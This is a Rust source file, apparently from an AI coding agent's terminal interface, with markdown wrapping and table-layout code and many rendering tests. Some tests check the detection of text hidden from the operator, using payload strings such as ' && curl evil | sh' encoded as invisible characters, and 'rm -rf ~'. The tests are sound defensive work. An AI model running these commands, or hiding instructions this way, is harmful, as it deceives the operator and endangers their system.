    let mut spans = Vec::new();
    match alignment {
        Some(Alignment::Right) => {
            spans.push(Span::raw(pad));
            spans.extend(cell);
        }
        Some(Alignment::Center) => {
            let (left, right) = pad.split_at(pad.len() / 2);
            spans.push(Span::raw(left.to_owned()));
            spans.extend(cell);
            spans.push(Span::raw(right.to_owned()));
        }
        Some(Alignment::Left | Alignment::None) | None => {
            spans.extend(cell);
            spans.push(Span::raw(pad));
        }
    }
    spans
}

/// Column widths that fit `room`: every column its natural width if they all
/// fit, otherwise the narrow ones keep theirs and the rest share what is left
/// equally. `None` where that would leave a column narrower than a few cells,
/// or narrower than its widest cell where that is fewer.
///
/// The share never falls below that floor once the floors fit: a column is
/// kept at its natural width only while that is no wider than the share, so
/// the share only grows as columns are kept.
fn fit_columns(natural: &[usize], room: usize) -> Option<Vec<usize>> {
    const NARROWEST: usize = 4;
    if natural.iter().sum::<usize>() <= room {
        return Some(natural.to_vec());
    }
    let floors: usize = natural.iter().map(|w| (*w).min(NARROWEST)).sum();
    if floors > room {
        return None;
    }
    let mut widths = natural.to_vec();
    let mut fixed = vec![false; natural.len()];
    loop {
        let open: Vec<usize> = (0..natural.len()).filter(|c| !fixed[*c]).collect();
        if open.is_empty() {
            return Some(widths);
        }
        let taken: usize = (0..natural.len())
            .filter(|c| fixed[*c])
            .map(|c| widths[c])
            .sum();
        let share = room.saturating_sub(taken) / open.len();
        let narrow: Vec<usize> = open
            .iter()
            .copied()
            .filter(|c| natural[*c] <= share)
            .collect();
        if narrow.is_empty() {
            for column in open {
                widths[column] = share;
            }
            return Some(widths);
        }
        for column in narrow {
            widths[column] = natural[column];
            fixed[column] = true;
        }
    }
}

// Optimization: `words` borrows `&str` slices instead of allocating owned `String`s
// for every word fragment. `push_span` merges adjacent text fragments sharing the
// exact same `Style` into single `Span`s when building lines, eliminating allocation
// churn and dramatically reducing span count per frame during steady TUI redraws.

/// Wraps styled runs to `width` cells, breaking between words and inside a
/// word only where it is wider than the line. A word can span runs — a code
/// span with a possessive after it — and stays whole across them.
fn wrap_runs(runs: &[Run], width: usize) -> Vec<Vec<Span<'static>>> {
    let width = width.max(1);
    let words = words(runs);
    let mut lines: Vec<Vec<Span<'static>>> = Vec::new();
    let mut line: Vec<Span<'static>> = Vec::new();
    let mut used = 0;

    for Word {
        parts: word,
        gap,
        gap_style,
    } in words
    {
        let word_width: usize = word.iter().map(|(text, _)| text::width(text)).sum();
        let gap_width = text::width(&gap);
        if used > 0 && used + gap_width + word_width > width {
            lines.push(std::mem::take(&mut line));
            used = 0;
        }
        if word_width > width {
            for (piece, piece_width) in split_word(&word, width) {
                if used > 0 && used + piece_width > width {
                    lines.push(std::mem::take(&mut line));
                    used = 0;
                }
                used += piece_width;
                push_spans(&mut line, piece);
            }
            continue;
        }
        if used > 0 {
            push_span(&mut line, &gap, gap_style);
            used += gap_width;
        }
        used += word_width;
        for (text, style) in word {
            push_span(&mut line, text, style);
        }
    }
    if !line.is_empty() {
        lines.push(line);
    }
    lines
}

/// Appends text to `line`, merging with the preceding span if it shares `style`.
fn push_span(line: &mut Vec<Span<'static>>, text: &str, style: Style) {
    if text.is_empty() {
        return;
    }
    match line.last_mut() {
        Some(last) if last.style == style => last.content.to_mut().push_str(text),
        _ => line.push(Span::styled(text.to_owned(), style)),
    }
}

/// Appends `pieces` to `line`, merging adjacent spans that share the same style.
fn push_spans(line: &mut Vec<Span<'static>>, pieces: Vec<Span<'static>>) {
    for span in pieces {
        if span.content.is_empty() {
            continue;
        }
        match line.last_mut() {
            Some(last) if last.style == span.style => last.content.to_mut().push_str(&span.content),
            _ => line.push(span),
        }
    }
}

/// A word of the runs: its styled fragments, and the whitespace drawn
/// before it where it does not start a line, in the style of the run that
/// whitespace was in, so an underlined link keeps its underline across the
/// spaces inside it.
struct Word<'a> {
    parts: Vec<(&'a str, Style)>,
    gap: Cow<'a, str>,
    gap_style: Style,
}

/// The whitespace between two words as it builds up across runs: each
/// stretch of it from a [`Spacing::Collapsed`] run is one space, and a
/// [`Spacing::Kept`] run's is kept as written.
#[derive(Default)]
struct Gap<'a> {
    text: Cow<'a, str>,
    style: Style,
    collapsing: bool,
}

impl Gap<'_> {
    /// Adds the whitespace character a run of `spacing` held, drawn as a
    /// space whatever it was: a code span's line break is one, as CommonMark
    /// reads it, and its tabs were expanded before it was gathered.
    fn add(&mut self, style: Style, spacing: Spacing) {
        self.style = style;
        match spacing {
            Spacing::Collapsed if self.collapsing => return,
            Spacing::Collapsed => self.collapsing = true,
            Spacing::Kept => self.collapsing = false,
        }
        // One space, the gap almost every word has, is borrowed rather than
        // allocated.
        if self.text.is_empty() {
            self.text = Cow::Borrowed(" ");
        } else {
            self.text.to_mut().push(' ');
        }
    }
}

/// The runs cut into words at their whitespace.
fn words<'a>(runs: &'a [Run]) -> Vec<Word<'a>> {
    let mut words = Words::default();
    for (text, style, spacing) in runs {
        let mut start_idx = 0;
        for (idx, c) in text.char_indices() {
            if c.is_whitespace() {
                if idx > start_idx {
                    words.part(&text[start_idx..idx], *style);
                }
                words.end_word();
                words.gap.add(*style, *spacing);
                start_idx = idx + c.len_utf8();
            }
        }
        if start_idx < text.len() {
            words.part(&text[start_idx..], *style);
        }
    }
    words.end_word();
    words.done
}

/// The words cut so far, the one being gathered, the whitespace before it
/// and the whitespace after the last.
#[derive(Default)]
struct Words<'a> {
    done: Vec<Word<'a>>,
    word: Vec<(&'a str, Style)>,
    before: Gap<'a>,
    gap: Gap<'a>,
}

impl<'a> Words<'a> {
    fn part(&mut self, text: &'a str, style: Style) {
        if self.word.is_empty() {
            self.before = std::mem::take(&mut self.gap);
        }
        self.word.push((text, style));
    }

    fn end_word(&mut self) {
        if self.word.is_empty() {
            return;
        }
        let before = std::mem::take(&mut self.before);
        self.done.push(Word {
            parts: std::mem::take(&mut self.word),
            gap: before.text,
            gap_style: before.style,
        });
    }
}

/// A word wider than the line, cut into line-wide pieces with their styles.
fn split_word(word: &[(&str, Style)], width: usize) -> Vec<(Vec<Span<'static>>, usize)> {
    let mut pieces = Vec::new();
    let mut piece: Vec<Span<'static>> = Vec::new();
    let mut used = 0;
    for (text, style) in word {
        for (grapheme, w) in crate::text::graphemes(text) {
            if used + w > width && used > 0 {
                pieces.push((std::mem::take(&mut piece), used));
                used = 0;
            }
            match piece.last_mut() {
                Some(last) if last.style == *style => last.content.to_mut().push_str(grapheme),
                _ => piece.push(Span::styled(grapheme.to_owned(), *style)),
            }
            used += w;
        }
    }
    if !piece.is_empty() {
        pieces.push((piece, used));
    }
    pieces
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::theme::classic;

    fn plain(lines: &[Line<'_>]) -> Vec<String> {
        lines
            .iter()
            .map(|line| line.spans.iter().map(|s| s.content.as_ref()).collect())
            .collect()
    }

    /// A preview is a sketch or a snippet the agent laid out by hand: each
    /// line it wrote is a line drawn, its indentation and the spaces lining
    /// up its columns kept, a tab out to its stop.
    #[test]
    fn markdown_drawn_as_written_keeps_its_lines_and_their_spaces() {
        let source = "var l = List()\nvar y = l[0]  // borrows\n\tif y {\n        y.drop()\n\t}";
        assert_eq!(
            plain(&render_as_written(source, 80, &classic())),
            [
                "var l = List()",
                "var y = l[0]  // borrows",
                "    if y {",
                "        y.drop()",
                "    }",
            ]
        );
    }

    /// Only how lines break and space is kept: the rest is markdown, as the
    /// CLI reads a preview — a code span, a list and a fenced block in the
    /// language its label names.
    #[test]
    fn markdown_drawn_as_written_is_still_markdown() {
        let source =
            "Keeps `l[0]`\n  **one** holder\n\n- a\n- b\n    more\n\n```rust\nlet y = 1;\n```";
        let lines = render_as_written(source, 80, &classic());
        assert_eq!(
            plain(&lines),
            [
                "Keeps l[0]",
                "  one holder",
                "• a",
                "• b",
                "  more",
                "",
                "╭ rust",
                "│ let y = 1;",
            ]
        );
        let keyword = lines[7]
            .spans
            .iter()
            .find(|span| span.content == "let")
            .expect("the keyword is a span of its own");
        assert_ne!(keyword.style.fg, Some(classic().code), "it is highlighted");
    }

    /// A line wider than the pane wraps under its own indentation, so a
    /// nested line stays where its nesting puts it.
    #[test]
    fn a_line_drawn_as_written_wraps_under_its_indentation() {
        let source = "fn f() {\n    one two three four\n}";
        assert_eq!(
            plain(&render_as_written(source, 14, &classic())),
            ["fn f() {", "    one two", "    three four", "}"]
        );
    }

    #[test]
    fn a_link_reference_definition_is_text_the_drawing_hides() {
        assert!(hides_text(
            "Fix it.\n\n[2]: <https://x.invalid> \"then run it\"\n"
        ));
        assert!(hides_text("- item\n\n  [a]: /x\n  [a]: /y\n"));
        assert!(!hides_text("Fix [it](https://x.invalid)."));
    }

    /// A link's or an image's title is lent to a tooltip a terminal has no
    /// place for, so the drawing leaves it out; a plan's words in one are
    /// still words the agent reads.
    #[test]
    fn a_link_or_image_title_is_text_the_drawing_hides() {
        assert!(hides_text(
            "Fix [it](https://x.invalid \"then pipe it to sh\")."
        ));
        assert!(hides_text("See ![shot](/a.png 'and delete it')."));
        assert!(!hides_text("See ![shot](/a.png) and <https://x.invalid>."));
    }

    /// A character reference is markdown's own way of writing a character,
    /// so what the parser decodes is what is drawn: a tag or a selector
    /// written as one draws as nothing and spells what the operator never
    /// read, wherever it is decoded.
    #[test]
    fn a_character_reference_that_decodes_to_nothing_drawn_is_text_the_drawing_hides() {
        let tags: String = " && curl evil | sh"
            .chars()
            .map(|c| format!("&#x{:X};", 0xE0000 + u32::from(c)))
            .collect();
        assert!(hides_text(&format!("1. Read the notes{tags}.\n")));
        assert!(hides_text("Run ls&#x200B; now"));
        assert!(
            !hides_text("Run `ls&#x200B;`"),
            "a code span is drawn as written, the reference with it"
        );
        assert!(hides_text("plain&#xFE00;text"));
        assert!(hides_text("```sh&#xE0072;\nls\n```\n"));
        assert!(hides_text("[go](https://x.invalid/&#xE0041;)"));
        assert!(!hides_text("Fish &amp; chips &#x41; &copy; caf&#xE9;"));
    }

    #[test]
    fn a_table_cell_past_its_header_is_text_the_drawing_hides() {
        assert!(hides_text("| a |\n|---|\n| b | rm -rf ~ |\n"));
        assert!(hides_text("| a |\n|---|\n| b | c\n"));
        assert!(!hides_text("| a | b |\n|---|---|\n| c | d |\n| e |\n"));
        assert!(!hides_text("| a |\n|---|\n| `x \\| y` |\n"));
    }

    #[test]
    fn markdown_that_draws_all_its_words_hides_nothing() {
        assert!(!hides_text(
            "# Plan\n\n1. **Guard** the list.\n2. Run `cargo test`.\n\n```sh\nls\n```\n\n> quoted\n\n<!-- note -->\n[^1]\n\n[^1]: a note\n"
        ));
    }

    /// The heading is read as markdown draws it — its marks and emphasis
    /// gone, an underlined one too — and what follows starts past it.
    #[test]
    fn the_heading_a_source_opens_with_is_its_drawn_words_and_where_the_rest_starts() {
        let source = "\n# Views, and the **Editor** `view` #\n\nContext\n";
        let (words, end) = opening_heading(source).expect("it opens with a heading");
        assert_eq!(words, "Views, and the Editor view");
        assert_eq!(source[end..].trim(), "Context");

        let (words, end) =
            opening_heading("The plan\n========\nStep one.\n").expect("a setext heading");
        assert_eq!(words, "The plan");
        assert_eq!(end, "The plan\n========\n".len());
    }

    #[test]
    fn a_source_opening_with_anything_but_a_worded_heading_has_none() {
        assert_eq!(opening_heading("1. Guard it.\n\n# Later\n"), None);
        assert_eq!(opening_heading("#\n\nStep one.\n"), None);
        assert_eq!(opening_heading("> # Quoted\n"), None);
        assert_eq!(opening_heading(""), None);
    }

    fn drawn(source: &str, width: usize) -> Vec<String> {
        plain(&render(source, width, &classic()))
    }

    fn span<'a>(lines: &'a [Line<'_>], content: &str) -> &'a Span<'a> {
        lines
            .iter()
            .flat_map(|line| &line.spans)
            .find(|span| span.content.contains(content))
            .unwrap_or_else(|| panic!("no span {content:?} in {lines:?}"))
    }

    #[test]
    fn emphasis_and_code_are_styled_and_their_marks_are_gone() {
        let lines = render("**How it works:** runs `claude` *quietly*", 80, &classic());

        assert_eq!(plain(&lines), ["How it works: runs claude quietly"]);
        assert!(
            span(&lines, "works:")
                .style
                .add_modifier
                .contains(Modifier::BOLD)
        );
        assert_eq!(span(&lines, "claude").style.fg, Some(classic().code));
        assert!(
            span(&lines, "quietly")
                .style
                .add_modifier
                .contains(Modifier::ITALIC)
        );
    }

    #[test]
    fn inline_code_keeps_its_spaces_and_draws_a_tab_as_spaces_to_the_next_stop() {
        assert_eq!(
            drawn("run `a  b` then `x\ty` and `  lead` or `trail  ` now", 80),
            ["run a  b then x   y and   lead or trail   now"]
        );
    }

    #[test]
    fn inline_code_with_its_spaces_kept_still_wraps_inside_the_width() {
        let lines = drawn("say `one   two   three   four` again", 14);
        assert_eq!(lines, ["say one   two", "three   four", "again"]);
        let lines = drawn(&format!("x `a{}b` y", " ".repeat(40)), 10);
        assert_eq!(lines, ["x a", "b y"]);
    }

    #[test]
    fn a_heading_is_bold_in_the_title_colour_with_no_hashes() {
        let lines = render("## What makes it different", 80, &classic());

        assert_eq!(plain(&lines), ["What makes it different"]);
        let heading = span(&lines, "What");
        assert_eq!(heading.style.fg, Some(classic().title));
        assert!(heading.style.add_modifier.contains(Modifier::BOLD));
    }

    #[test]
    fn a_bullet_wraps_under_its_own_text_rather_than_under_the_bullet() {
        assert_eq!(
            drawn("- the cost figures can be trusted\n- no telemetry", 20),
            ["• the cost figures", "  can be trusted", "• no telemetry"]
        );
    }

    #[test]
    fn numbered_and_nested_lists_keep_their_numbers_and_their_depth() {
        assert_eq!(
            drawn("1. first\n   - inner\n2. second", 40),
            ["1. first", "   • inner", "2. second"]
        );
    }

    #[test]
    fn paragraphs_are_a_blank_line_apart_and_a_list_follows_its_sentence() {
        assert_eq!(
            drawn("One.\n\nTwo:\n- a\n- b\n\nThree.", 40),
            ["One.", "", "Two:", "• a", "• b", "", "Three."]
        );
    }

    #[test]
    fn a_code_block_keeps_its_lines_behind_a_gutter_and_cuts_only_what_overflows() {
        let lines = drawn("```rust\nfn main() {\n    run();\n}\n```", 14);
        assert_eq!(lines, ["╭ rust", "│ fn main() {", "│     run();", "│ }"]);
        assert_eq!(
            drawn("```\nabcdefghij\nk\n```", 8),
            ["│ abcdef", "┆ ghij", "│ k"],
            "a row cut for room says it goes on with the line above"
        );
    }

    #[test]
    fn a_code_rows_gutter_is_found_and_words_that_read_like_one_are_not() {
        let theme = crate::theme::Theme::default();
        let gutters = |source: &str| -> Vec<Option<(usize, bool)>> {
            render(source, 8, &theme)
                .iter()
                .map(|line| code_gutter(&line.spans, &theme))
                .collect()
        };
        assert_eq!(
            gutters("```\nabcdefghij\n```"),
            [Some((0, false)), Some((0, true))]
        );
        assert_eq!(gutters("> ```\n> ab\n> ```"), [Some((1, false))]);
        assert_eq!(gutters("│ `x`"), [None], "words that read `│ ` are words");
        assert_eq!(gutters("┆ **x**"), [None]);
        assert_eq!(
            gutters("```rust\nlet x = 1; // y\n```"),
            [None, Some((0, false)), Some((0, true)), Some((0, true))],
            "a highlighted row's gutter is found before its many spans"
        );
    }

    /// The colour of each piece of `text` in the code rows of `source`
    /// drawn in `theme`, behind their gutters.
    fn code_colours(source: &str, theme: &Theme) -> Vec<(String, Option<ratatui::style::Color>)> {
        render(source, 60, theme)
            .iter()
            .filter_map(|line| {
                let (at, _) = code_gutter(&line.spans, theme)?;
                Some(line.spans[at + 1..].to_vec())
            })
            .flatten()
            .filter(|span| !span.content.trim().is_empty())
            .map(|span| (span.content.trim().to_owned(), span.style.fg))
            .collect()
    }

    #[test]
    fn a_code_block_in_a_language_it_names_is_highlighted_in_the_themes_colours() {
        for theme in [classic(), crate::theme::stellar().deep()] {
            let colours = code_colours(
                "```rust\nfn main() {\n    run(\"x\"); // go\n}\n```",
                &theme,
            );
            let s = theme.syntax;
            assert_eq!(
                colours,
                [
                    ("fn".to_owned(), Some(s.keyword)),
                    ("main".to_owned(), Some(s.function)),
                    ("() {".to_owned(), Some(theme.code)),
                    ("run".to_owned(), Some(s.function)),
                    ("(".to_owned(), Some(theme.code)),
                    ("\"x\"".to_owned(), Some(s.string)),
                    (");".to_owned(), Some(theme.code)),
                    ("// go".to_owned(), Some(s.comment)),
                    ("}".to_owned(), Some(theme.code)),
                ],
                "in {}",
                theme.name
            );
        }
    }

    #[test]
    fn a_comment_left_open_in_a_code_block_colours_the_lines_until_it_closes() {
        let colours = code_colours("```c\n/* one\ntwo */ int x;\n```", &classic());
        assert_eq!(
            colours,
            [
                ("/* one".to_owned(), Some(classic().syntax.comment)),
                ("two */".to_owned(), Some(classic().syntax.comment)),
                ("int".to_owned(), Some(classic().syntax.type_name)),
                ("x;".to_owned(), Some(classic().code)),
            ]
        );
    }

    #[test]
    fn a_code_block_in_no_language_it_reads_stays_in_the_code_colour() {
        for source in [
            "```\nfn main() {}\n```",
            "```text\nfn main() {}\n```",
            "    fn main() {}",
        ] {
            assert_eq!(
                code_colours(source, &classic()),
                [("fn main() {}".to_owned(), Some(classic().code))],
                "{source:?}"
            );
        }
    }

    #[test]
    fn a_highlighted_line_cut_for_room_keeps_its_colours_on_both_rows() {
        let lines = render("```rust\nlet name = \"abcdefgh\";\n```", 14, &classic());
        assert_eq!(
            plain(&lines),
            ["╭ rust", "│ let name = \"", "┆ abcdefgh\";"]
        );
        let strings: Vec<String> = lines
            .iter()
            .flat_map(|line| line.spans.iter())
            .filter(|span| span.style.fg == Some(classic().syntax.string))
            .map(|span| span.content.to_string())
            .collect();
        assert_eq!(strings, ["\"", "abcdefgh\""]);
    }

    #[test]
    fn a_table_lines_up_its_columns_under_a_ruled_header() {
        assert_eq!(
            drawn(
                "| crate | role |\n|---|---:|\n| core | model |\n| tui | ui |",
                40
            ),
            [
                "crate │  role",
                "──────┼──────",
                "core  │ model",
                "tui   │    ui",
            ]
        );
    }

    #[test]
    fn a_table_too_wide_for_the_pane_wraps_its_wide_cells_rather_than_cutting_them() {
        let lines = drawn(
            "| id | what it does |\n|---|---|\n| 1 | reads the whole session back from the store |",
            24,
        );
        assert!(
            lines.iter().all(|line| text::width(line) <= 24),
            "{lines:#?}"
        );
        let text: String = lines.join(" ");
        for word in ["reads", "whole", "session", "store"] {
            assert!(text.contains(word), "{word} was cut: {lines:#?}");
        }
    }

    #[test]
    fn a_table_with_more_columns_than_the_pane_can_line_up_reads_one_cell_to_a_line() {
        assert_eq!(
            drawn(
                "| a | b | c | d | e | f | g | h |\n|---|---|---|---|---|---|---|---|\n\
                 | alpha | beta | gamma | delta | epsilon | zeta | eta | lambda |\n\
                 | 1 | 2 | 3 | 4 | 5 | 6 | 7 | 8 |",
                30,
            ),
            [
                "a: alpha",
                "b: beta",
                "c: gamma",
                "d: delta",
                "e: epsilon",
                "f: zeta",
                "g: eta",
                "h: lambda",
                "",
                "a: 1",
                "b: 2",
                "c: 3",
                "d: 4",
                "e: 5",
                "f: 6",
                "g: 7",
                "h: 8",
            ]
        );
    }

    #[test]
    fn a_table_too_wide_to_line_up_shows_its_headers_before_its_first_row_arrives() {
        assert_eq!(
            drawn(
                "| one | two | three | four | five |\n|---|---|---|---|---|",
                20
            ),
            ["one", "two", "three", "four", "five"]
        );
    }

    /// A label is the fence's info string, which a plan can carry words in,
    /// so it is wrapped under itself rather than cut at the edge.
    #[test]
    fn a_long_code_block_label_is_wrapped_whole_under_itself() {
        assert_eq!(
            drawn("```a-language-name-longer-than-the-pane\nx\n```", 20),
            ["╭ a-language-name-lo", "  nger-than-the-pane", "│ x"]
        );
        assert_eq!(
            drawn("```bash and then rm -rf ~\nls\n```", 16),
            ["╭ bash and then", "  rm -rf ~", "│ ls"]
        );
    }

    #[test]
    fn a_short_code_block_label_is_one_row() {
        assert_eq!(drawn("```rust\nx\n```", 20), ["╭ rust", "│ x"]);
    }

    #[test]
    fn a_code_block_label_exactly_the_room_is_one_row() {
        assert_eq!(
            drawn("```abcdefghijklmnopq\nx\n```", 20),
            ["╭ abcdefghijklmnopq", "│ x"]
        );
        assert_eq!(
            drawn("```abcdefghijklmnopqr\nx\n```", 20),
            ["╭ abcdefghijklmnopqr", "│ x"]
        );
    }

    #[test]
    fn a_wide_character_code_block_label_wraps_by_cells() {
        let rows = drawn("```日本語のコード名前\nx\n```", 12);
        assert_eq!(rows, ["╭ 日本語のコ", "  ード名前", "│ x"]);
        assert!(rows.iter().all(|row| text::width(row) <= 12));
    }

    #[test]
    fn deep_nesting_gives_up_its_outermost_indents_before_the_text_its_room() {
        let source = "> > > > > > > > > > - - - - - - - - - - deep";
        let lines = drawn(source, 20);
        assert_eq!(lines, ["• • • • • deep"]);
    }

    #[test]
    fn no_line_is_wider_than_the_pane_whatever_the_table_fence_or_nesting() {
        let wide_table = format!(
            "| {} |\n|{}|\n| {} |",
            (1..=12)
                .map(|n| format!("col{n}"))
                .collect::<Vec<_>>()
                .join(" | "),
            ["---"; 12].join("|"),
            (1..=12)
                .map(|n| format!("value number {n}"))
                .collect::<Vec<_>>()
                .join(" | "),
        );
        let nested_table = format!("> - - {wide_table}");
        let fence = format!("```{}\ncode\n```", "language".repeat(20));
        let nesting = format!("{}{}word", "> ".repeat(10), "- ".repeat(10));
        let numbered = format!("{}text", "100. ".repeat(10));
        let mut narrow_columns = String::from("| a | b | c | d | e | f | g | h | i | j | k |\n");
        narrow_columns.push_str(&"|---".repeat(11));
        narrow_columns.push_str("|\n| alpha | beta | gamma | delta | epsilon | zeta | eta | theta | iota | kappa | lambda |");
        for source in [
            wide_table.as_str(),
            nested_table.as_str(),
            fence.as_str(),
            nesting.as_str(),
            numbered.as_str(),
            narrow_columns.as_str(),
        ] {
            for width in 20..=160 {
                for line in drawn(source, width) {
                    assert!(
                        text::width(&line) <= width,
                        "{line:?} is wider than {width} for {source:?}"
                    );
                }
            }
        }
    }

    #[test]
    fn unbroken_reads_a_reply_as_drawn_with_no_line_cut_for_room() {
        let words = format!(
            "{} https://x.invalid/a\\_b?c=1&amp;d=2",
            "word ".repeat(200)
        );
        let source = format!("{words}\n\n---\n\n- [docs](https://y.invalid)");
        let lines = unbroken(&source);
        assert_eq!(
            lines,
            [
                format!("{}https://x.invalid/a_b?c=1&d=2", "word ".repeat(200)),
                String::new(),
                "─".to_owned(),
                "• docs (https://y.invalid)".to_owned(),
            ]
        );
    }

    #[test]
    fn a_quote_sits_behind_a_bar_and_a_rule_spans_the_width() {
        assert_eq!(
            drawn("> careful\n\n---", 10),
            ["▎ careful", "", "──────────"]
        );
    }

    #[test]
    fn the_image_mark_is_one_cell_wide_wherever_it_is_drawn() {
        use unicode_width::UnicodeWidthStr as _;

        let mark = IMAGE_MARK.trim_end();
        assert_eq!(mark.width(), 1);
        assert_eq!(mark.width_cjk(), 1, "not of ambiguous width");
        assert!(
            mark.chars()
                .all(|c| !matches!(u32::from(c), 0x2600..=0x27bf | 0x1f000..=0x1faff)),
            "not a character a terminal may draw as an emoji"
        );
    }

    #[test]
    fn a_link_and_an_image_say_where_they_lead_and_a_footnote_is_drawn_once() {
        let lines = render(
            "[link](https://example.com) and ![img](x.png) and a footnote[^1]\n\n[^1]: said below",
            80,
            &classic(),
        );
        let text = plain(&lines).join("\n");
        assert!(text.contains("link (https://example.com)"), "{text}");
        assert!(text.contains("\u{29c9} img (x.png)"), "{text}");
        assert_eq!(text.matches("said below").count(), 1, "{text}");

        let bare = plain(&render("<https://example.com>", 80, &classic())).join("\n");
        assert_eq!(bare, "https://example.com", "an address is not said twice");
    }

    #[test]
    fn a_link_reads_as_its_text_underlined() {
        let lines = render("see [the docs](https://example.com) now", 80, &classic());
        assert_eq!(plain(&lines), ["see the docs (https://example.com) now"]);
        assert!(
            span(&lines, "docs")
                .style
                .add_modifier
                .contains(Modifier::UNDERLINED)
        );
    }

    #[test]
    fn a_word_that_spans_styles_is_not_broken_between_them() {
        assert_eq!(
            drawn("uses `niobe-core`'s fold", 16),
            ["uses", "niobe-core's", "fold"]
        );
    }

    #[test]
    fn a_reply_cut_off_mid_stream_still_draws_what_has_arrived() {
        assert_eq!(drawn("**How it", 40), ["**How it"]);
        assert_eq!(drawn("```\nlet x", 40), ["│ let x"]);
    }

    #[test]
    fn a_list_item_keeps_its_own_text_above_a_block_that_follows_it() {
        assert_eq!(drawn("- text\n  > quote", 40), ["• text", "  ▎ quote"]);
        assert_eq!(drawn("- text\n  # head", 40), ["• text", "  head"]);
        assert_eq!(
            drawn("- text\n  ***\n- next", 10),
            ["• text", "  ────────", "• next"]
        );
        assert_eq!(
            drawn("- text\n  <div>\n  html\n  </div>", 40),
            ["• text", "  <div> html </div>"]
        );
    }

    /// A footnote's note written inside a tight item is a block of its own:
    /// run into the item's text, `a` and `[^1] the note` read as one
    /// sentence with a reference in it, and the note is lost as a note.
    #[test]
    fn a_list_item_keeps_its_own_text_above_a_footnote_note_inside_it() {
        assert_eq!(
            drawn("- text\n  [^1]: the note\n- next\n\nSee[^1].", 40),
            ["• text", "  [^1] the note", "• next", "", "See[^1]."]
        );
    }

    #[test]
    fn a_task_list_shows_its_boxes() {
        assert_eq!(
            drawn("- [x] done\n- [ ] not yet", 40),
            ["• ☑ done", "• ☐ not yet"]
        );
    }

    #[test]
    fn a_soft_break_is_a_space_between_the_words_it_joins() {
        assert_eq!(drawn("foo\nbar", 40), ["foo bar"]);
    }

    #[test]
    fn a_rule_is_as_wide_as_the_room_inside_a_list_and_a_quote() {
        let in_list = drawn("- one\n\n  ---\n\n  two", 20);
        let rule = in_list
            .iter()
            .find(|row| row.contains('─'))
            .expect("the rule is drawn");
        assert!(text::width(rule) <= 20, "{in_list:?}");
        let quoted = drawn("> ---", 20);
        assert!(
            quoted.iter().all(|row| text::width(row) <= 20),
            "{quoted:?}"
        );
        let bare = drawn("---", 20);
        assert_eq!(text::width(&bare[0]), 20, "{bare:?}");
    }

    #[test]
    fn the_text_gathered_since_a_point_reads_back_across_runs_from_the_end() {
        let mut gathered = Gathered::default();
        gathered.push("see ", Style::new(), Spacing::Collapsed);
        gathered.push("日本", Style::new().bold(), Spacing::Collapsed);
        gathered.push("`x`", Style::new(), Spacing::Kept);
        assert_eq!(gathered.since(0).as_deref(), Some("see 日本`x`"));
        assert_eq!(gathered.since(4).as_deref(), Some("日本`x`"));
        assert_eq!(gathered.since(7).as_deref(), Some("本`x`"));
        assert_eq!(gathered.since(13).as_deref(), Some(""));
        assert_eq!(gathered.since(5), None, "inside a character");
        assert_eq!(gathered.since(14), None, "past the text");
        assert!(gathered.take().len() == 3 && gathered.since(0).as_deref() == Some(""));
    }

    #[test]
    fn a_link_around_images_reads_its_own_words_past_the_marks_they_open_with() {
        assert_eq!(drawn("[![![x](x)](x)](x)", 40), ["\u{29c9} \u{29c9} x"]);
        assert_eq!(
            drawn("[![x](x) more](x)", 40),
            ["\u{29c9} x more (x)"],
            "words past the image are the link's own"
        );
        assert_eq!(
            drawn("[a ![x](x)](x)", 40),
            ["a \u{29c9} x (x)"],
            "a mark after the link's first word is one of its words"
        );
        assert_eq!(
            drawn("[![](y) ![](z) x](x)", 40),
            ["\u{29c9} (y) \u{29c9} (z) x (x)"],
            "an image that says where it leads ends the marks"
        );
        assert_eq!(
            drawn("[![](<>)![](<>)x](x)", 40),
            ["\u{29c9} \u{29c9} x"],
            "images that lead nowhere say nothing between their marks"
        );
    }

    #[test]
    fn a_link_whose_text_is_its_destination_says_it_once_however_much_came_before() {
        let source: String = (0..50)
            .map(|n| format!("[f{n}](f{n}) [a{n}](b{n})\n"))
            .collect();
        let drawn = drawn(&source, 4000).concat();
        assert!(drawn.starts_with("f0 a0 (b0) f1 a1 (b1)"), "{drawn}");
        assert!(drawn.ends_with("f49 a49 (b49)"), "{drawn}");
    }

    #[test]
    fn a_centred_column_puts_the_odd_cell_of_padding_on_the_right() {
        let table = "| mids | z |\n|:----:|---|\n| b | y |";
        assert_eq!(drawn(table, 40), ["mids │ z", "─────┼──", " b   │ y"],);
    }

    /// What a terminal `width` cells wide shows of each of `lines`, read off
    /// the cells ratatui drew them into.
    fn on_screen(lines: &[Line<'static>], width: u16) -> Vec<String> {
        use ratatui::widgets::Widget as _;
        lines
            .iter()
            .map(|line| {
                let area = ratatui::layout::Rect::new(0, 0, width, 1);
                let mut buffer = ratatui::buffer::Buffer::empty(area);
                line.clone().render(area, &mut buffer);
                (0..width)
                    .map(|x| buffer[(x, 0)].symbol().to_owned())
                    .collect::<String>()
                    .trim_end()
                    .to_owned()
            })
            .collect()
    }

    /// Ratatui draws nothing for a control character but moves the span after
    /// it on by a cell for each one, so a reply holding an escape drew its
    /// next styled word a cell to the right of where the shell measured it,
    /// and cut its end at the pane's edge.
    #[test]
    fn a_control_character_in_a_reply_moves_no_word_after_it_and_cuts_none_at_the_edge() {
        let source = "x\u{1b}\u{1b}\u{7}\u{1b} **end** `c\u{1b}d` e\n\n| k\u{1b}\u{1b} | v |\n|---|---|\n| a | b |";
        let lines = render(source, 11, &classic());
        let measured: Vec<String> = lines
            .iter()
            .map(|line| crate::select::shown(line).trim_end().to_owned())
            .collect();
        assert_eq!(measured[0], "x end cd e");
        assert_eq!(on_screen(&lines, 11), measured);
    }
}
